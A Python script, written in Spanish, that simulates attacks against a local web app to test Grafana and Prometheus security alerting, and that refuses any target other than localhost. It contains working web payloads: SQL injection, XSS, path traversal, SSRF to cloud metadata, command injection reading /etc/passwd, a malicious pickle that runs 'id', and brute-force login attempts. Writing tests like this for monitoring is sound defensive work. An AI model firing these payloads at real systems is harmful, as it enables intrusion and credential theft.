"""Genera tráfico de ataque CONTROLADO contra TU app local para probar la
monitorización (Grafana + alertas de Prometheus). Úsalo solo contra localhost.
Uso: python scripts/simular_ataques.py [http://localhost:5000]"""
import re
import sys

import requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost:5000"
if not re.match(r"^https?://(localhost|127\.0\.0\.1|host\.docker\.internal)(:\d+)?$", BASE):
    sys.exit("Por seguridad este script solo se ejecuta contra localhost.")

s = requests.Session()


def csrf(ruta="/login"):
    m = re.search(r'name="_csrf" value="([^"]+)"', s.get(BASE + ruta, timeout=5).text)
    return m.group(1) if m else ""


def mostrar(nombre, r):
    print(f"{nombre:<38} -> HTTP {r.status_code}")


print("== 1. Usuario autenticado (jperez) que intenta abusar de la app ==")
mostrar("login legítimo jperez", s.post(BASE + "/login", data={"usuario": "jperez", "password": "123456", "_csrf": csrf()}, timeout=5, allow_redirects=False))
mostrar("IDOR /perfil/3 (perfil ajeno)", s.get(BASE + "/perfil/3", timeout=5))
mostrar("path traversal /factura", s.get(BASE + "/factura", params={"archivo": "../../app.py"}, timeout=5))
mostrar("SSRF metadata cloud", s.get(BASE + "/vista-previa", params={"url": "http://169.254.169.254/latest/meta-data/"}, timeout=5))
mostrar("bypass admin ?rol=admin", s.get(BASE + "/admin/usuarios", params={"rol": "admin"}, timeout=5))
mostrar("inyección de comandos", s.get(BASE + "/diagnostico", params={"host": "127.0.0.1; cat /etc/passwd"}, timeout=5))

print("== 2. Inyección SQL / XSS en /buscar ==")
for q in ["' OR 1=1 --", "<script>alert(1)</script>"]:
    mostrar(f"buscar {q}", s.get(BASE + "/buscar", params={"q": q}, timeout=5))

print("== 3. Deserialización insegura (pickle que ejecutaría 'id') ==")
mostrar("preferencias pickle", s.post(BASE + "/preferencias", data={"datos": "gASVHQAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjAJpZJSFlFKULg==", "_csrf": csrf("/preferencias")}, timeout=5))

print("== 4. CSRF (POST sin token, desde otra sesión) ==")
mostrar("comentario sin token", requests.post(BASE + "/comentarios", data={"texto": "x"}, timeout=5))

print("== 5. Fuerza bruta contra /login (8 intentos) ==")
s.get(BASE + "/logout", timeout=5)
for i in range(8):
    mostrar(f"login jperez / clave{i}", s.post(BASE + "/login", data={"usuario": "jperez", "password": f"clave{i}", "_csrf": csrf()}, timeout=5))
print("(Tu IP queda bloqueada 5 minutos para /login: es el control anti fuerza bruta funcionando.)")

print("\nRevisa ahora el dashboard 'TiendaSegura - Seguridad en Producción' en http://localhost:3000")
print("y las alertas en http://localhost:9090/alerts")
